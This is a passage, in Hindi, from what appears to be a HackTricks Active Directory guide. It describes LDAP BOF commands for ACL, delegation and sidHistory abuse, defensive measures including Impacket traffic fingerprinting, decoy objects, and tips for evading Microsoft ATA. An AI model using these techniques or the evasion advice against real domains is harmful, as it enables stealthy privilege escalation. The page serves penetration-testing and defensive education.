- ACL-केंद्रित कमांड, जैसे `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite`, और `add-dcsync`, किसी भी AD ऑब्जेक्ट पर WriteDACL/WriteOwner को पासवर्ड रीसेट, समूह सदस्यता पर नियंत्रण, या PowerShell/ADSI आर्टिफ़ैक्ट छोड़े बिना DCSync प्रतिकृति विशेषाधिकारों में बदल देते हैं। `remove-*` समकक्ष कमांड इंजेक्ट किए गए ACE को साफ़ करते हैं।

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>प्रतिनिधिमंडल, रोस्टिंग और Kerberos का दुरुपयोग

- `add-spn`/`set-spn` तुरंत एक समझौता किए गए उपयोगकर्ता को Kerberoastable बना देते हैं; `add-asreproastable` (UAC टॉगल) पासवर्ड को छुए बिना उसे AS-REP रोस्टिंग के लिए चिह्नित करता है।
- प्रतिनिधिमंडल मैक्रो (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) बीकन से `msDS-AllowedToDelegateTo`, UAC फ़्लैग या `msDS-AllowedToActOnBehalfOfOtherIdentity` को फिर से लिखते हैं, जिससे constrained/unconstrained/RBCD हमले के रास्ते सक्षम होते हैं और रिमोट PowerShell या RSAT की ज़रूरत समाप्त हो जाती है।

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistory इंजेक्शन, OU स्थानांतरण और हमले की सतह को आकार देना

- `add-sidhistory` नियंत्रित प्रिंसिपल के SID इतिहास में विशेषाधिकार प्राप्त SID इंजेक्ट करता है ([SID-History Injection](sid-history-injection.md) देखें), जिससे LDAP/LDAPS के ज़रिए पूरी तरह से चुपचाप पहुँच विरासत में मिलती है।
- `move-object` कंप्यूटरों या उपयोगकर्ताओं का DN/OU बदलता है, जिससे हमलावर `set-password`, `add-groupmember` या `add-spn` का उपयोग करने से पहले संपत्तियों को सौंपे गए अधिकारों के दायरे में ला सकता है। स्थानांतरण की अनुमतियों और विरासत जाँचों के लिए [OU स्थानांतरण और विरासत में मिले अधिकार](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) देखें।
- सीमित दायरे वाले हटाने के कमांड (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` आदि) ऑपरेटर द्वारा क्रेडेंशियल या पर्सिस्टेंस हासिल कर लेने के बाद तुरंत बदलाव वापस लेने देते हैं, जिससे टेलीमेट्री न्यूनतम रहती है।

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure और Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>कुछ सामान्य बचाव उपाय

[**क्रेडेंशियल की सुरक्षा के बारे में यहाँ और जानें।**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**क्रेडेंशियल सुरक्षा के लिए बचाव उपाय**

- **डोमेन एडमिन पर प्रतिबंध**: यह अनुशंसा की जाती है कि डोमेन एडमिन को केवल डोमेन कंट्रोलर पर लॉग इन करने की अनुमति हो और अन्य होस्ट पर उनका उपयोग न किया जाए।
- **सर्विस अकाउंट के विशेषाधिकार**: सुरक्षा बनाए रखने के लिए सेवाएँ डोमेन एडमिन (DA) विशेषाधिकारों के साथ नहीं चलनी चाहिए।
- **विशेषाधिकारों की समय-सीमा**: जिन कार्यों के लिए DA विशेषाधिकारों की आवश्यकता होती है, उनकी अवधि सीमित होनी चाहिए। यह इस तरह किया जा सकता है: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **LDAP रिले को कम करने के उपाय**: इवेंट ID 2889/3074/3075 का ऑडिट करें और फिर LDAP MITM/रिले प्रयासों को रोकने के लिए DC/क्लाइंट पर LDAP साइनिंग तथा LDAPS चैनल बाइंडिंग लागू करें।

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Impacket गतिविधि की प्रोटोकॉल-स्तरीय पहचान

यदि आप आम AD ट्रेडक्राफ़्ट का पता लगाना चाहते हैं, तो **केवल ऑपरेटर के नियंत्रण वाले आर्टिफ़ैक्ट पर निर्भर न रहें** , जैसे कि बदले हुए बाइनरी नाम, सेवा नाम, अस्थायी बैच फ़ाइलें या आउटपुट पथ। पहले यह तय करें कि वैध Windows क्लाइंट [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC और WMI ट्रैफ़िक कैसे बनाते हैं; फिर ऐसे **कार्यान्वयन संबंधी विचित्र पैटर्न** खोजें जो ऑपरेटर द्वारा `psexec.py` में बदलाव करने के बाद भी बने रहते हैं, `wmiexec.py`, `dcomexec.py`, `atexec.py` या `ntlmrelayx.py`।<sup>[[8]](#references)</sup>

- **उच्च-विश्वसनीयता वाले स्वतंत्र संकेत** (अपने स्वयं के बेसलाइन से सत्यापन के बाद):
  - `auth_context_id = 79231 + ctx_id` का उपयोग करके प्रमाणीकृत DCE/RPC
  - `0xff` से भरा हुआ DCE/RPC प्रमाणीकरण पैडिंग
  - LDAP Kerberos बाइंड, जो एक raw Kerberos `AP-REQ` को सीधे SPNEGO `mechToken` में रखते हैं
  - ASCII जैसे दिखने वाले `ClientGuid` मानों वाले SMB2/3 negotiate अनुरोध
  - गैर-मानक namespace `//./root/cimv2` का उपयोग करने वाला WMI `IWbemLevel1Login::NTLMLogin`
  - हार्डकोड किए गए Kerberos nonce मान
- **सहसंबंध/स्कोरिंग सुविधाओं के रूप में बेहतर**:
  - कम या दोहराई गई Kerberos etype सूचियाँ, असामान्य/अनुपस्थित `PA-DATA`, या TGS-REQ etype क्रम, जो मूल Windows से अलग हो
  - ऐसे NTLM Type 1 संदेश जिनमें संस्करण की जानकारी न हो, या ऐसे Type 3 संदेश जिनमें होस्ट नाम null हों
  - SPNEGO के बजाय DCE/RPC में भेजा गया raw NTLMSSP, DCE/RPC verification trailers का न होना, या SPNEGO/Kerberos OID का मेल न खाना
  - एक ही होस्ट/उपयोगकर्ता/सत्र/समय-अवधि से ऐसी कई विशेषताएँ, किसी एक कमज़ोर फ़ील्ड से कहीं अधिक मज़बूत संकेत देती हैं
- **स्वतंत्र अलर्ट के रूप में नहीं, बल्कि अतिरिक्त संदर्भ के लिए उपयोग करें**:
  - डिफ़ॉल्ट फ़ाइल नाम, आउटपुट पथ, यादृच्छिक सेवा नाम, अस्थायी बैच नाम, डिफ़ॉल्ट कंप्यूटर खाता नाम और टूल-विशिष्ट HTTP/WebDAV/RDP/MSSQL स्ट्रिंग
  - ऑपरेटर इन्हें आसानी से बदल सकते हैं; इनका सर्वोत्तम उपयोग यह समझाने में है कि विभिन्न प्रोटोकॉल में फैला कोई क्लस्टर संदिग्ध क्यों है
- **परिचालन संबंधी टिप्पणियाँ**:
  - इनमें से कुछ संकेतों के लिए डिक्रिप्ट किया गया ट्रैफ़िक, [PCAP/Zeek पार्सिंग](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW या सेवा-पक्ष की दृश्यता आवश्यक है
  - अलर्ट में शामिल करने से पहले Samba/Linux क्लाइंट, उपकरणों और पुराने सॉफ़्टवेयर के साथ सत्यापन करें
  - बेसलाइन पर भरोसा बढ़ने के साथ-साथ डिटेक्शन को अतिरिक्त संदर्भ से हंटिंग और फिर अलर्टिंग तक ले जाएँ

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**धोखे की तकनीकों को लागू करना**

- धोखे की तकनीकों को लागू करने में जाल बिछाना शामिल है, जैसे कि ऐसे दिखावटी उपयोगकर्ता या कंप्यूटर बनाना जिनकी विशेषताओं में कभी समाप्त न होने वाले पासवर्ड या Delegation के लिए Trusted के रूप में चिह्नित होना शामिल हो। विस्तृत तरीके में विशिष्ट अधिकारों वाले उपयोगकर्ता बनाना या उन्हें उच्च-विशेषाधिकार समूहों में जोड़ना शामिल है।<sup>[[2]](#references)</sup>
- एक व्यावहारिक उदाहरण में इन जैसे टूल का उपयोग शामिल है: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- धोखे की तकनीकों को लागू करने के बारे में अधिक जानकारी [GitHub पर Deploy-Deception](https://github.com/samratashok/Deploy-Deception) में मिल सकती है।

### <span class="translation-source-anchor" id="identifying-deception"></span>**धोखे की पहचान करना**

- **उपयोगकर्ता ऑब्जेक्ट के लिए**: संदिग्ध संकेतों में असामान्य ObjectSID, कम बार लॉगऑन, निर्माण की तारीखें और खराब पासवर्ड प्रयासों की कम संख्या शामिल हैं।
- **सामान्य संकेत**: संभावित दिखावटी ऑब्जेक्ट के एट्रिब्यूट की तुलना वास्तविक ऑब्जेक्ट के एट्रिब्यूट से करने पर विसंगतियाँ सामने आ सकती हैं। [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) जैसे टूल ऐसी धोखाधड़ी की पहचान करने में मदद कर सकते हैं।

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**डिटेक्शन प्रणालियों को चकमा देना**

- **Microsoft ATA पहचान से बचाव**:
  - **उपयोगकर्ता गणना**: ATA की पहचान से बचने के लिए डोमेन कंट्रोलर पर सत्रों की गणना से बचें।
  - **टिकट प्रतिरूपण**: टिकट बनाने के लिए **aes** कुंजियों का उपयोग करने से NTLM पर डाउनग्रेड किए बिना पहचान से बचने में मदद मिलती है।
  - **DCSync हमले**: ATA की पहचान से बचने के लिए गैर-डोमेन कंट्रोलर से हमले को अंजाम देने की सलाह दी जाती है, क्योंकि डोमेन कंट्रोलर से सीधे ऐसा करने पर अलर्ट ट्रिगर होंगे।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [डोमेन ट्रस्ट पर हमलों के लिए एक मार्गदर्शिका](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Active Directory में धोखे के लिए ट्रस्ट गढ़ना](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [डोमेन एडमिन से एंटरप्राइज़ एडमिन तक](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF संग्रह – Active Directory के शोषण के लिए इन-मेमोरी LDAP टूलकिट](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! NTLM हैश को शब्दसूची के रूप में हथियार बनाना](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD लैब) – समुद्री लुटेरे](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Impacket का विश्लेषण](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Netlogon के ज़रिए Active Directory खातों पर कब्ज़ा](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - CVE-2020-1472 से जुड़ी Netlogon सुरक्षित चैनल कनेक्शनों में बदलावों का प्रबंधन कैसे करें](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [भूले-बिसरे Null Session और MS-RPC इंटरफ़ेस की पड़ताल](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [क्या SID फ़िल्टर डोमेन के बीच सुरक्षा सीमा है? (भाग 4) - SID फ़िल्टरिंग को दरकिनार करने पर शोध](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [क्या SID फ़िल्टर डोमेन के बीच सुरक्षा सीमा है? (भाग 5) - Golden GMSA ट्रस्ट हमला - चाइल्ड से पैरेंट तक](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [क्या SID फ़िल्टर डोमेन के बीच सुरक्षा सीमा है? (भाग 6) - स्कीमा परिवर्तन वाला ट्रस्ट हमला - चाइल्ड से पैरेंट तक](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [ESC5 के साथ DA से EA तक](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [AD CS का दुरुपयोग करके 5 मिनट में चाइल्ड डोमेन के एडमिन से एंटरप्राइज़ एडमिन तक पहुँचना: एक अनुवर्ती लेख](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [आस्तीन में एक ACE: Active Directory DACL बैकडोर डिज़ाइन करना](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [NetExec pre2k मॉड्यूल का स्रोत](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership एट्रिब्यूट](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
